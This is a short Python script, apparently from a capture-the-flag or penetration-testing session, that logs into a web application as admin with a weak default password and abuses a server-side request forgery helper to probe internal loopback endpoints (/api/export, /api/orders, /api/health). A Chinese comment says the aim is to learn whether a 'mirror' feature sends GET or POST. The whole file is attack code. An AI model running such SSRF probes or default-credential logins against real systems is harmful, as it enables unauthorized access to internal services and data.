from h import login, ssrf, txt
s=login("admin","123456")
# 判断 mirror 用的是 GET 还是 POST：/api/export 只允许 POST
for u in ["http://127.1:8080/api/export","http://127.1:8080/api/orders","http://127.1:8080/api/health"]:
    print(u, "=>", ssrf(s,u))
